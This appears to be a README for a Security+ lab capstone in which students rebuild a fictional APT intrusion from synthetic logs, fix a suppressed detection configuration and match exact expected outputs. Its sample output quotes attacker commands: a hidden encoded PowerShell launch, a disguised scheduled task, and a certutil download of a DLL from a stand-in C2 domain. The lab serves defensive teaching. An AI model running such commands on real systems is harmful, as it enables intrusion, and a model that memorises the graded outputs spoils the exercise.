# Lab 02-12 — APT Intrusion Reconstruction Capstone

| Item | Value |
|---|---|
| Lab ID | `secplus-lab-02-12-apt-intrusion-reconstruction` |
| Track / Module | Security — CompTIA Security+ — [02 Threats, Vulnerabilities, and Mitigations](../../README.md) |
| Level | 3 Advanced |
| Difficulty | Advanced |
| Estimated time | 300 minutes |
| Platforms | VirtualBox, Hyper-V, VMware Workstation |
| Requirements | Ubuntu 24.04 + Python 3 (free); Wazuh/OpenSearch optional (free) |
| Exam mapping | CompTIA Security+ SY0-801 — 2.1.a, 2.2.a–c, 2.3.a–e, 2.3.g, 2.3.h, 2.3.j, 2.3.k, 2.3.n, 2.5.a–e, 2.5.g |
| Validation status | Static review — `reconstruct.py` was **run here** with both configurations; section 10 is real output. Wazuh/OpenSearch were not run |

## 1. Objective

- Reconstruct a multi-stage intrusion across **nine sources** with different formats and time zones, and label every
  step with its threat vector and indicator.
- Troubleshoot a **detection handover**: suppressions, time zones, thresholds and threat-intel dates that silently hide
  an attack, while keeping an approved penetration test out of the incident.
- Decide with evidence whether the activity is an **APT**, and attribute it to an actor type, motivation and
  attributes with a stated confidence and alternatives.

**Success criteria (measurable):** your repaired `config/handover.json` prints exactly
`20 detections shown, 1 suppressed (CHG-2026-1188 approved pentest); events loaded: 34`; your kill-chain table has a
row for each of the seven stages in the answer key with dates in UTC; your attribution states the four APT criteria with
one piece of evidence each and names two alternative hypotheses.

## 2. Scenario

On 30 December the sector ISAC warns `corp.example.com` that GREY HERON infrastructure was seen talking to "a company in
your sector". The SOC's dashboard shows nothing alarming. The detection engineer who maintained the correlation rules
left in June; their handover configuration is still in production. You are the incident lead: rebuild what happened
since 14 December, fix the detections, and brief management on who is behind it. (This lab continues the story of the
"printer technician" from lab 02-08.)

## 3. Required Devices

| Device | Role | Suggested image | Free option | Qty |
|---|---|---|---|---|
| SOC1 | Runs `reconstruct.py`; optional SIEM | Ubuntu 24.04, Python 3.10+ (Wazuh/OpenSearch via Docker optional) | Yes | 1 |
| SW1 | Management segment | Hypervisor internal network | Yes | 1 |

## 4. Topology

```mermaid
flowchart LR
    subgraph SRC["Evidence (data/)"]
        M["mail.csv UTC"]
        P["proxy.csv UTC"]
        V["vpn-local.csv UTC+3"]
        I["idp.csv UTC"]
        E["edr.jsonl UTC"]
        B["badge-local.csv UTC+3"]
        N["ndr.csv UTC"]
        T["ti-feed.json"]
        C["change-calendar.csv"]
    end
    SRC --> R["reconstruct.py on SOC1 10.2.99.60<br/>normalise -> detect -> suppress"]
    CFG["config/*.json"] --> R
    R --> TL["UTC timeline + incident brief"]
```

## 5. IP Addressing Table

| Address | Role |
|---|---|
| 10.2.99.60 | SOC1 |
| 10.2.10.21 | omar's workstation |
| 10.2.10.40 | CL4 (anna) |
| 10.2.100.30 | SRV1 (backup server, persistence and exfiltration) |
| 10.2.100.199 | Rogue device in the server VLAN (MAC 02:de:ad:00:00:77) |
| 203.0.113.77 / .78 | Attacker VPN and SaaS session sources |
| 198.51.100.200 | Approved penetration tester (CHG-2026-1188) |
| update-check.example.net, sso-corp.example.net | C2 and phishing domains (ISAC indicators) |

## 6. VLAN Table

| VLAN | Subnet | Notes |
|---|---|---|
| 10 USERS | 10.2.10.0/24 | omar, anna |
| 99 MGMT | 10.2.99.0/24 | SOC |
| 100 SERVERS | 10.2.100.0/24 | Wrongly suppressed as a whole in the handover configuration |

## 7. Configuration Files

| File | Purpose |
|---|---|
| [scripts/reconstruct.py](scripts/reconstruct.py) | Normalisation, detection rules, suppressions, timeline |
| [config/handover.json](config/handover.json) | Production configuration from the handover — start here |
| [config/reference.json](config/reference.json) | Reference configuration (check only at the end) |
| [data/](data/) | The nine evidence files |
| [answer-key/ANSWER-KEY.md](answer-key/ANSWER-KEY.md) | Faults, kill chain, attribution |

## 8. Implementation Steps

1. **Inventory the evidence.** For each file, note its time zone, its key fields and which questions it can answer. Two
   sources are in local time (UTC+3): which ones, and how does the engine handle them (`source_utc_offsets`)?
2. **Run the production configuration.** `python3 scripts/reconstruct.py --config config/handover.json --data data`.
   Read the footer first: five detections are suppressed — by what, and since when?
3. **Hand-build the timeline.** Before trusting the engine, read the raw files and write your own UTC timeline. Compare:
   every event you consider malicious that is missing from the output is a lead to a fault.
4. **Fix the configuration one change at a time**, re-running after each. Expect masking: fixing the suppression reveals
   the approved pentest as a false positive — handle it with a *scoped, expiring* suppression tied to the change ticket,
   not by deleting the rule.
5. **Threat intelligence life cycle.** Check which indicators in `ti-feed.json` are active on the as-of date, which one
   is expired, and what the engine does with each. Explain how likelihood changes once three indicators match.
6. **Kill chain.** Group the 20 detections into stages (delivery, initial access, foothold, physical intrusion,
   persistence, command and control, exfiltration/anti-forensics) and name the vector of each stage.
7. **APT decision and attribution.** Test the four APT criteria (advanced, persistent, targeted, stealthy) against the
   evidence. Compare the observed TTPs with the actor profile in the feed; write type, motivation, internal/external,
   resources, sophistication, confidence and alternatives.
8. **Brief management** in five sentences: what happened, impact (what was taken), likelihood of recurrence, actions
   taken, decisions needed (e.g. involve law enforcement, notify the partner whose mailbox was abused earlier).
9. **Optional — SIEM.** Load the CSV/JSON files into Wazuh or OpenSearch and re-create three rules (MFA fatigue,
   impossible travel, beacon) as correlation searches.

## 9. Verification

| Check | How | Expected |
|---|---|---|
| Footer | last line of the output | `20 detections shown, 1 suppressed (CHG-2026-1188 approved pentest); events loaded: 34` |
| Time zone | impossible-travel line | `omar: SA (idp) -> NL (vpn) in 10 min` |
| Persistence visible | `grep "persistence task"` | 2026-12-23 06:06Z |
| C2 visible | `grep -E "beacon\|IoC update-check"` | beacon line + IoC line |
| Pentest excluded | `grep 198.51.100.200` | no output |

## 10. Expected Output

Real output from this repository's run with the **reference** configuration:

```text
$ python3 reconstruct.py --config ../config/reference.json --data ../data
2026-12-14 07:30Z 2.3.c 2.5.d        QR lure                 mail: 2026-12-14T07:30:00Z omar@corp.example.com pmo@falcon-review.examp
2026-12-14 07:30Z 2.1.a 2.5.e        threat-intel IoC        IoC sso-corp.example.net (GREY HERON (fictional)) first seen in mail
2026-12-14 07:41Z 2.3.b 2.5.d        credential harvest      proxy: 2026-12-14T07:41:00Z omar 10.2.10.21 sso-corp.example.net /login 
2026-12-15 06:08Z 2.1.a 2.5.e        threat-intel IoC        IoC 203.0.113.77 (GREY HERON (fictional)) first seen in idp
2026-12-15 06:10Z 2.5.g              MFA fatigue             5 push denials then approval for omar from 203.0.113.77
2026-12-15 06:10Z 2.5.e 2.3.g        impossible travel       omar: SA (idp) -> NL (vpn) in 10 min
2026-12-16 08:05Z 2.3.d 2.5.d        macro attachment        mail: 2026-12-16T08:05:00Z ap-team@corp.example.com po@supplier-orders.e
2026-12-16 08:19Z 2.5.a              fileless PowerShell     edr: WINWORD.EXE -> powershell.exe -nop -w hidden -enc (no file written)
2026-12-16 08:30Z 2.3.e              cookie theft            edr: browser cookie database read by powershell.exe
2026-12-16 09:02Z 2.3.e 2.5.e        session token reuse     session t-5521 reused from 203.0.113.78 (first 10.2.10.40)
2026-12-23 05:41Z 2.5.b 2.3.k 2.3.n  tailgating              visitor printer technician denied, li granted at SERVER-ROOM 30 s later
2026-12-23 06:05Z 2.3.j              malicious USB           edr: HID 'Storage Device' inserted, keystrokes injected
2026-12-23 06:06Z 2.3.a 2.3.h        persistence task        edr: schtasks /create /tn GoogleUpdateTaskCore /sc daily /st 02:00 /tr r
2026-12-23 06:07Z 2.3.h              LOLBin download         edr: certutil -urlcache -f http://update-check.example.net/u.dll C:\Prog
2026-12-23 06:07Z 2.1.a 2.5.e        threat-intel IoC        IoC update-check.example.net (GREY HERON (fictional)) first seen in edr
2026-12-23 06:10Z 2.5.c              rogue device            ndr: SERVERS VLAN port Gi2/0/7: 02:de:ad:00:00:77 (locally administered)
2026-12-23 06:12Z 2.5.c              ARP spoofing (on-path)  ndr: 10.2.100.1 now claimed by 02:de:ad:00:00:77
2026-12-29 02:00Z 2.3.a 2.5.e        beacon                  10.2.100.30 -> update-check.example.net: 6 requests, interval 24.0 h
2026-12-29 03:10Z 2.5.e              exfiltration volume     10.2.100.30 sent 4.2 GB to storage.files.example.net
2026-12-29 03:30Z 2.5.e              log cleared             edr: event 1102 security log cleared by svc-backup

20 detections shown, 1 suppressed (CHG-2026-1188 approved pentest); events loaded: 34
```

The handover configuration, by contrast:

```text
$ python3 reconstruct.py --config ../config/handover.json --data ../data
2026-12-14 07:30Z 2.3.c 2.5.d        QR lure                 mail: 2026-12-14T07:30:00Z omar@corp.example.com pmo@falcon-review.examp
2026-12-14 07:41Z 2.3.b 2.5.d        credential harvest      proxy: 2026-12-14T07:41:00Z omar 10.2.10.21 sso-corp.example.net /login 
2026-12-16 08:05Z 2.3.d 2.5.d        macro attachment        mail: 2026-12-16T08:05:00Z ap-team@corp.example.com po@supplier-orders.e
2026-12-16 08:19Z 2.5.a              fileless PowerShell     edr: WINWORD.EXE -> powershell.exe -nop -w hidden -enc (no file written)
2026-12-16 08:30Z 2.3.e              cookie theft            edr: browser cookie database read by powershell.exe
2026-12-16 09:02Z 2.3.e 2.5.e        session token reuse     session t-5521 reused from 203.0.113.78 (first 10.2.10.40)
2026-12-23 05:41Z 2.5.b 2.3.k 2.3.n  tailgating              visitor printer technician denied, li granted at SERVER-ROOM 30 s later
2026-12-23 06:10Z 2.5.c              rogue device            ndr: SERVERS VLAN port Gi2/0/7: 02:de:ad:00:00:77 (locally administered)
2026-12-23 06:12Z 2.5.c              ARP spoofing (on-path)  ndr: 10.2.100.1 now claimed by 02:de:ad:00:00:77

9 detections shown, 5 suppressed (noisy server VLAN (temporary, 2026-06)); events loaded: 34
```

## 11. Troubleshooting Scenarios

The six faults in `config/handover.json` are the core exercise ([answer key](answer-key/ANSWER-KEY.md)). Two more:

**Fault A — duplicate detections.** Add a second impossible-travel rule with `max_minutes: 600`. *Symptom:* the same
login appears twice with different rule names. *Root cause:* overlapping rules without deduplication inflate alert
counts and analyst workload. *Fix:* one rule per behaviour, tuned with severity tiers rather than copies.

**Fault B — the beacon disappears after a clock change.** Add 400 seconds to one proxy timestamp. *Symptom:* the
jitter test fails (`max_jitter_s` 60). *Root cause:* a single skewed log source or a jittered implant defeats strict
periodicity tests. *Fix:* tolerate jitter, combine with threat-intel and destination-rarity signals, and keep NTP
healthy on log sources.

## 12. Final Solution

`config/reference.json` reproduces the full intrusion (section 10). The answer key contains the fault table, the
kill-chain table and the attribution with confidence and alternatives.

## 13. Lessons Learned

- **Suppressions are risk acceptances**: they need a narrow scope, an owner, a reason and an expiry date.
- **Normalise time first** — one wrong offset breaks every correlation that depends on order or proximity.
- Thresholds copied without data (10 denials, 50 beacons, 40 GB) create blind spots; tune them on real baselines.
- An APT is defined by **capability, persistence, targeting and stealth**, not by a name in a feed; attribution is a
  confidence statement with alternatives.
- > **ملاحظة:** الاستثناء (Suppression) الدائم لشبكة كاملة يُخفي المهاجم تماماً؛ كل استثناء يجب أن يكون محدوداً وله تاريخ انتهاء ومالك.

## 14. Cleanup and Reset

- Restore the handover configuration with `git checkout -- config/handover.json`.
- If you loaded the data into Wazuh/OpenSearch, delete the index (for example `DELETE lab0212-*`) and stop the containers.
- Shred any printed briefing that contains the synthetic names and badge details.
